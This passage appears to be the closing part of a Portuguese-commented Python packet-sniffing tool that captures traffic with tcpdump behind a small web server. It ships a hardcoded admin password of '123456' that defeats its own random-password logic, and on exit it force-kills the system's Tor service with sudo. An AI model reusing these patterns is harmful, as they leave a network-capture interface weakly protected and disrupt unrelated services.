        Path(args.saida).write_text(json.dumps(exportar_json(an, cap.info, pk), ensure_ascii=False, indent=2, default=str), encoding="utf-8")
        log.info(f"JSON salvo em {args.saida}", extra=L("ARQUIVO"))
        cap.gravar_leitura_final(Path(args.saida).resolve().parent)
    print(relatorio_texto(an, cap.info, detalhado=args.verbose))
    print(leitura_texto(cap.leitura_final(finalizada=True)))


def banner(args, url):
    print(f"""
\033[92m  ┌──────────────────────────────────────────────────────────────────┐
  │{f"ANALISADOR DE PACOTES — MODO ESCUTA  v{VERSAO}":^66}│
  │{"somente escuta passiva · nenhum pacote é transmitido":^66}│
  └──────────────────────────────────────────────────────────────────┘\033[0m
   Interface web : \033[96m{url}\033[0m
   Usuário       : \033[93m{args.usuario}\033[0m
   Senha         : \033[93m{args.senha}\033[0m{'   (gerada aleatoriamente — use --senha ou ANALISADOR_SENHA para fixar)' if args.senha_gerada else ''}
   Sessões em    : {args.pasta_base}/{PREFIXO_SESSAO}*/
   Privilégios   : {'root ✔' if os.geteuid() == 0 else 'usuário comum (usará sudo -n tcpdump)'}
   Ctrl+C para encerrar
""", flush=True)


def _cleanup_crash():
    """🛡️ PROTEÇÃO CONTRA CRASH: Se programa crashar, Tor é desligado automaticamente"""
    try:
        subprocess.run(["sudo", "systemctl", "stop", "tor"],
                     timeout=3, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        try:
            subprocess.run(["sudo", "pkill", "-9", "tor"],
                         timeout=2, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except:
            pass

def main():
    # Registrar proteção: se programa crashar, Tor é desligado automaticamente
    atexit.register(_cleanup_crash)

    ap = argparse.ArgumentParser(description=f"{NOME_APP} v{VERSAO}",
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog="Exemplos:\n"
                                        "  sudo python3 %(prog)s\n"
                                        "  sudo python3 %(prog)s --senha 'MinhaSenha!'\n"
                                        "  python3 %(prog)s --analisar-pcap captura.pcap --filtro 'dns or http' --saida out.json\n")
    ap.add_argument("--host", default="127.0.0.1", help="endereço de escuta (padrão 127.0.0.1)")
    ap.add_argument("--porta", type=int, default=PORTA_PADRAO, help=f"porta HTTP (padrão {PORTA_PADRAO})")
    ap.add_argument("--usuario", default=os.environ.get("ANALISADOR_USUARIO", "admin"))
    ap.add_argument("--senha", default=os.environ.get("ANALISADOR_SENHA", "123456"))
    ap.add_argument("--pasta-base", default=None, help=f"onde criar {PREFIXO_SESSAO}* (padrão ~/Área de trabalho)")
    ap.add_argument("--max-pacotes", type=int, default=50000, help="pacotes mantidos em memória")
    ap.add_argument("-i", "--interface", default=None, help="interface p/ --auto-iniciar (padrão any)")
    ap.add_argument("-f", "--filtro", default=None, help="filtro BPF (auto-iniciar) ou de exibição (offline)")
    ap.add_argument("--auto-iniciar", action="store_true", help="inicia a escuta assim que o servidor sobe")
    ap.add_argument("--analisar-pcap", metavar="ARQ", help="analisa um .pcap/.pcapng existente (offline) e grava a leitura final")
    ap.add_argument("--saida", help="arquivo JSON de saída (offline)")
    ap.add_argument("-v", "--verbose", action="store_true", help="imprime cada pacote no terminal + log DEBUG")
    args = ap.parse_args()

    args.pasta_base = Path(args.pasta_base).expanduser() if args.pasta_base else pasta_area_de_trabalho()
    args.pasta_base.mkdir(parents=True, exist_ok=True)
    args.senha_gerada = not args.senha
    if not args.senha:
        args.senha = secrets.token_urlsafe(9)
    log, memlog = configurar_log(args.pasta_base / f"{PREFIXO_SESSAO}logs_servidor", args.verbose)
    log.info(f"{NOME_APP} v{VERSAO} | Python {sys.version.split()[0]} | pasta base {args.pasta_base}")

    if args.analisar_pcap:
        return modo_offline(args, log)

    # ✅ Inicializar Camadas 7-8 (Criptografia + Auditoria)
    _init_crypto_and_audit()

    app = App(args, log, memlog)
    Handler.app = app
    if args.host not in ("127.0.0.1", "localhost", "::1"):
        log.warning(f"Servidor exposto em {args.host}: qualquer host da rede poderá tentar autenticar. "
                    f"Prefira um túnel SSH (ssh -L {args.porta}:127.0.0.1:{args.porta}).", extra=L("SEGURANÇA"))
    srv = ThreadingHTTPServer((args.host, args.porta), Handler)
    srv.daemon_threads = True
    url = f"http://{'127.0.0.1' if args.host in ('0.0.0.0', '') else args.host}:{args.porta}"
    banner(args, url)

    # 📝 Registrar inicialização no log de sessão
    app.session_logger.registrar("inicio", f"SERVIDOR INICIADO v{VERSAO}")
    app.session_logger.registrar("url", f"Rodando em {url}")

    # Obter hash do git se disponível
    try:
        hash_git = subprocess.run(["git", "rev-parse", "--short", "HEAD"],
                                  capture_output=True, text=True, timeout=2).stdout.strip()
        if hash_git:
            app.session_logger.registrar("hash", f"Hash: {hash_git}")
    except:
        pass

    app.session_logger.registrar("usuario", f"Usuário: {args.usuario}")

    if not app.html.exists():
        log.warning(f"Interface {ARQ_INTERFACE} não encontrada em {app.html.parent}")

    def encerrar(*_):
        if app.encerrando:
            return
        app.encerrando = True
        app.session_logger.registrar("encerrado", "SERVIDOR ENCERRADO")
        log.info("Encerrando servidor...")

        # Desligar Tor automaticamente
        try:
            subprocess.run(["sudo", "systemctl", "stop", "tor"],
                         timeout=5, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            log.info("Tor desligado automaticamente.")
            app.session_logger.registrar("tor", "Tor desligado")
        except:
            try:
                subprocess.run(["sudo", "pkill", "-9", "tor"],
                             timeout=3, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except:
                pass

        try:
            app.cap.parar("servidor encerrado")
        finally:
            threading.Thread(target=srv.shutdown, daemon=True).start()

    signal.signal(signal.SIGINT, encerrar)
    signal.signal(signal.SIGTERM, encerrar)
    if args.auto_iniciar:
        try:
            app.cap.iniciar(args.interface or "any", args.filtro or "", hop=True, hop_banda="ambas")
        except (RuntimeError, ValueError) as e:
            log.error(f"Auto-início falhou: {e}", extra=L("CAPTURA"))
    try:
        srv.serve_forever(poll_interval=0.5)
    finally:
        srv.server_close()
        log.info("Servidor finalizado.")



if __name__ == "__main__":
    main()
